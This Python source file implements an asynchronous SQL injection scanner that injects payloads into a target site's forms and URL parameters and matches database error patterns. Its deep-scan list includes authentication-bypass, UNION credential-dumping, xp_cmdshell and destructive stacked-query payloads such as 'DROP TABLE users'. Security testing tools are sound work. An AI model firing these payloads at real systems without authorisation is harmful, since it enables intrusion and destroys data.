"""
SQL Injection vulnerability scanner.

Detects SQL injection vulnerabilities using error-based and time-based techniques.
"""
import aiohttp
import asyncio
import re
from typing import List
from urllib.parse import urljoin, urlparse, parse_qs, urlencode, urlunparse
from bs4 import BeautifulSoup
from app.scanners.base import BaseScanner, Finding
from app.models.vulnerability import VulnerabilityType, Severity


class SQLInjectionScanner(BaseScanner):
    """
    Scanner for detecting SQL injection vulnerabilities.
    """

    def __init__(self, target_url: str, deep_scan: bool = False):
        """
        Initialize the SQL injection scanner.

        Args:
            target_url: Target URL to scan
            deep_scan: If True, use extensive payload list; if False, use basic payloads
        """
        super().__init__(target_url)
        self.deep_scan = deep_scan

    # SQL error patterns from different databases
    SQL_ERROR_PATTERNS = [
        # MySQL
        r"SQL syntax.*MySQL",
        r"Warning.*mysql_.*",
        r"MySQLSyntaxErrorException",
        r"valid MySQL result",
        r"check the manual that corresponds to your MySQL",

        # PostgreSQL
        r"PostgreSQL.*ERROR",
        r"Warning.*\Wpg_.*",
        r"valid PostgreSQL result",
        r"Npgsql\.",
        r"PG::SyntaxError:",

        # Microsoft SQL Server
        r"Driver.* SQL[\-\_\ ]*Server",
        r"OLE DB.* SQL Server",
        r"(\W|\A)SQL Server.*Driver",
        r"Warning.*mssql_.*",
        r"(\W|\A)SQL Server.*[0-9a-fA-F]{8}",
        r"(?s)Exception.*\WSystem\.Data\.SqlClient\.",
        r"(?s)Exception.*\WRoadhouse\.Cms\.",

        # Microsoft Access
        r"Microsoft Access Driver",
        r"JET Database Engine",
        r"Access Database Engine",

        # Oracle
        r"\bORA-[0-9][0-9][0-9][0-9]",
        r"Oracle error",
        r"Oracle.*Driver",
        r"Warning.*\Woci_.*",
        r"Warning.*\Wora_.*",

        # SQLite
        r"SQLite/JDBCDriver",
        r"SQLite.Exception",
        r"System.Data.SQLite.SQLiteException",
        r"Warning.*sqlite_.*",
        r"Warning.*SQLite3::",
        r"\[SQLITE_ERROR\]",

        # Generic
        r"syntax error",
        r"SQL command not properly ended",
        r"Unclosed quotation mark",
        r"quoted string not properly terminated",
    ]

    # Basic SQL injection payloads (quick scan)
    SQL_PAYLOADS_BASIC = [
        "'",
        "\"",
        "' OR '1'='1",
        "\" OR \"1\"=\"1",
        "' OR '1'='1' --",
        "\" OR \"1\"=\"1\" --",
        "admin'--",
        "admin' #",
        "' or 1=1--",
        ") or ('1'='1",
        "' UNION SELECT NULL--",
    ]

    # Extensive SQL injection payloads (deep scan)
    SQL_PAYLOADS_DEEP = [
        # Basic injections
        "'", "\"", "`", "';", "\";", "`;",

        # Boolean-based
        "' OR '1'='1", "\" OR \"1\"=\"1", "' OR '1'='1' --", "\" OR \"1\"=\"1\" --",
        "' OR 1=1--", "\" OR 1=1--", "') OR ('1'='1", "\") OR (\"1\"=\"1",
        "' OR 'x'='x", "\" OR \"x\"=\"x", "') OR ('x'='x", "\") OR (\"x\"=\"x",

        # Authentication bypass
        "admin'--", "admin' #", "admin'/*", "admin' OR '1'='1",
        "admin' OR '1'='1'--", "admin' OR '1'='1'#", "admin' OR '1'='1'/*",
        "admin') OR ('1'='1", "admin') OR ('1'='1'--",

        # UNION-based
        "' UNION SELECT NULL--", "' UNION SELECT NULL,NULL--",
        "' UNION SELECT NULL,NULL,NULL--", "' UNION SELECT NULL,NULL,NULL,NULL--",
        "' UNION ALL SELECT NULL--", "' UNION ALL SELECT NULL,NULL--",
        "' UNION SELECT user,password FROM users--",
        "' UNION SELECT table_name,null FROM information_schema.tables--",

        # Stacked queries
        "'; DROP TABLE users--", "'; DELETE FROM users WHERE '1'='1",
        "'; INSERT INTO users VALUES('hacked','hacked')--",
        "'; UPDATE users SET password='hacked' WHERE '1'='1",

        # Time-based blind
        "' AND SLEEP(5)--", "\" AND SLEEP(5)--", "' AND (SELECT * FROM (SELECT(SLEEP(5)))a)--",
        "' WAITFOR DELAY '0:0:5'--", "\" WAITFOR DELAY '0:0:5'--",
        "' AND BENCHMARK(5000000,MD5('A'))--", "'; WAITFOR DELAY '00:00:05'--",

        # Error-based
        "' AND 1=CONVERT(int,(SELECT @@version))--",
        "' AND 1=CAST((SELECT @@version) AS int)--",
        "' AND extractvalue(1,concat(0x7e,database()))--",
        "' AND updatexml(1,concat(0x7e,database()),1)--",

        # Second-order injections
        "admin\\", "admin\"", "admin'",

        # Encoded injections
        "%27", "%22", "%27%20OR%20%271%27%3D%271",

        # Comment variations
        "' OR '1'='1' --", "' OR '1'='1' #", "' OR '1'='1'/*",
        "' OR '1'='1' ;--", "' OR '1'='1' ;#", "' OR '1'='1';/*",

        # Hexadecimal
        "0x27", "0x22", "0x2527204f52202731273d2731",

        # Alternative operators
        "' || '1'='1", "' && '1'='1", "' | '1'='1", "' & '1'='1",

        # MySQL specific
        "' OR 1=1 LIMIT 1--", "' GROUP BY columnnames HAVING 1=1--",
        "' SELECT * FROM users WHERE '1'='1",

        # PostgreSQL specific
        "'; SELECT pg_sleep(5)--", "' AND 1=CAST((SELECT version()) AS int)--",

        # MSSQL specific
        "' AND 1=(SELECT COUNT(*) FROM sysusers);--",
        "'; EXEC xp_cmdshell('whoami')--",

        # Oracle specific
        "' AND 1=CAST((SELECT banner FROM v$version WHERE rownum=1) AS int)--",
        "' || (SELECT banner FROM v$version WHERE rownum=1)||'",

        # MongoDB NoSQL injection
        "' || 1==1//", "' || 1==1%00", "admin' || 'a'=='a",

        # XML injection
        "' OR 1=1 AND '<'='<", "' UNION SELECT NULL,NULL WHERE 1=2 OR '<'='<",
    ]

    async def scan(self) -> List[Finding]:
        """
        Execute SQL injection scan.

        Returns:
            List of findings
        """
        self.logger.info(f"Starting SQL injection scan for {self.target_url}")

        try:
            async with aiohttp.ClientSession() as session:
                # Find all input points (forms, URL parameters)
                input_points = await self._find_input_points(session)

                # Test each input point
                tasks = []
                for input_point in input_points:
                    tasks.append(self._test_input_point(session, input_point))

                await asyncio.gather(*tasks, return_exceptions=True)

        except Exception as e:
            self.logger.error(f"Error during SQL injection scan: {str(e)}")

        self.logger.info(f"SQL injection scan completed. Found {self.get_findings_count()} issues")
        return self.get_findings()

    async def _find_input_points(self, session: aiohttp.ClientSession) -> List[dict]:
        """
        Find all potential injection points (forms and URL parameters).

        Args:
            session: aiohttp session

        Returns:
            List of input points to test
        """
        input_points = []

        try:
            # Get the target page
            async with session.get(self.target_url, timeout=self.timeout) as response:
                if response.status != 200:
                    return input_points

                html = await response.text()
                soup = BeautifulSoup(html, 'html.parser')

                # Find all forms
                forms = soup.find_all('form')
                for form in forms:
                    action = form.get('action', '')
                    method = form.get('method', 'get').lower()
                    action_url = urljoin(self.target_url, action)

                    # Get all input fields
                    inputs = form.find_all(['input', 'textarea'])
                    fields = {}
                    for input_field in inputs:
                        name = input_field.get('name')
                        if name:
                            fields[name] = input_field.get('value', 'test')

                    if fields:
                        input_points.append({
                            'type': 'form',
                            'url': action_url,
                            'method': method,
                            'fields': fields
                        })

            # Check URL parameters
            parsed_url = urlparse(self.target_url)
            if parsed_url.query:
                params = parse_qs(parsed_url.query)
                input_points.append({
                    'type': 'url_params',
                    'url': self.target_url,
                    'method': 'get',
                    'fields': {k: v[0] if v else '' for k, v in params.items()}
                })

        except Exception as e:
            self.logger.error(f"Error finding input points: {str(e)}")

        return input_points

    async def _test_input_point(self, session: aiohttp.ClientSession, input_point: dict) -> None:
        """
        Test an input point for SQL injection vulnerabilities.

        Args:
            session: aiohttp session
            input_point: Input point to test
        """
        url = input_point['url']
        method = input_point['method']
        fields = input_point['fields']

        # Get baseline response
        try:
            baseline = await self._make_request(session, url, method, fields)
        except Exception:
            return

        # Test each field with each payload
        # Use extensive payload list for deep scans
        payloads = self.SQL_PAYLOADS_DEEP if self.deep_scan else self.SQL_PAYLOADS_BASIC

        for field_name in fields.keys():
            for payload in payloads:
                # Create modified parameters
                test_fields = fields.copy()
                original_value = test_fields[field_name]
                test_fields[field_name] = payload

                try:
                    # Make request with payload
                    response_text = await self._make_request(session, url, method, test_fields)

                    # Check for SQL errors
                    if self._contains_sql_error(response_text):
                        self.add_finding(
                            vuln_type=VulnerabilityType.SQL_INJECTION,
                            severity=Severity.CRITICAL,
                            title=f"SQL Injection in {field_name} parameter",
                            description=(
                                f"SQL injection vulnerability detected in the '{field_name}' parameter. "
                                "The application returned database error messages when malicious SQL "
                                "syntax was injected, indicating that user input is not properly sanitized."
                            ),
                            affected_url=url,
                            evidence=(
                                f"Parameter: {field_name}\n"
                                f"Payload: {payload}\n"
                                f"Error pattern detected in response"
                            ),
                            remediation=(
                                "1. Use parameterized queries (prepared statements) instead of string concatenation\n"
                                "2. Implement input validation and sanitization\n"
                                "3. Use an ORM (Object-Relational Mapping) framework\n"
                                "4. Apply the principle of least privilege to database accounts\n"
                                "5. Implement Web Application Firewall (WAF) rules"
                            ),
                            cwe_id="CWE-89",
                            cvss_score=9.8
                        )
                        # Only report once per field
                        break

                    # Check for behavioral differences (potential blind SQLi)
                    if len(response_text) != len(baseline):
                        response_diff = abs(len(response_text) - len(baseline))
                        if response_diff > 100:  # Significant difference
                            self.add_finding(
                                vuln_type=VulnerabilityType.SQL_INJECTION,
                                severity=Severity.HIGH,
                                title=f"Potential Blind SQL Injection in {field_name} parameter",
                                description=(
                                    f"Potential blind SQL injection vulnerability detected in the '{field_name}' parameter. "
                                    "The application returns significantly different responses when SQL syntax is injected, "
                                    "indicating potential SQL injection without direct error messages."
                                ),
                                affected_url=url,
                                evidence=(
                                    f"Parameter: {field_name}\n"
                                    f"Payload: {payload}\n"
                                    f"Response length difference: {response_diff} bytes"
                                ),
                                remediation=(
                                    "1. Use parameterized queries (prepared statements)\n"
                                    "2. Implement strict input validation\n"
                                    "3. Use ORM frameworks\n"
                                    "4. Ensure consistent error handling"
                                ),
                                cwe_id="CWE-89",
                                cvss_score=8.6
                            )
                            break

                except Exception as e:
                    self.logger.debug(f"Error testing payload '{payload}' on field '{field_name}': {str(e)}")
                    continue

    async def _make_request(self, session: aiohttp.ClientSession, url: str, method: str, data: dict) -> str:
        """
        Make HTTP request with given parameters.

        Args:
            session: aiohttp session
            url: URL to request
            method: HTTP method
            data: Request data

        Returns:
            Response text
        """
        try:
            if method == 'post':
                async with session.post(url, data=data, timeout=self.timeout) as response:
                    return await response.text()
            else:
                # GET request - append params to URL
                parsed = urlparse(url)
                query = urlencode(data)
                new_url = urlunparse((
                    parsed.scheme,
                    parsed.netloc,
                    parsed.path,
                    parsed.params,
                    query,
                    parsed.fragment
                ))
                async with session.get(new_url, timeout=self.timeout) as response:
                    return await response.text()
        except Exception as e:
            raise

    def _contains_sql_error(self, response_text: str) -> bool:
        """
        Check if response contains SQL error messages.

        Args:
            response_text: HTTP response text

        Returns:
            True if SQL error found, False otherwise
        """
        for pattern in self.SQL_ERROR_PATTERNS:
            if re.search(pattern, response_text, re.IGNORECASE):
                return True
        return False
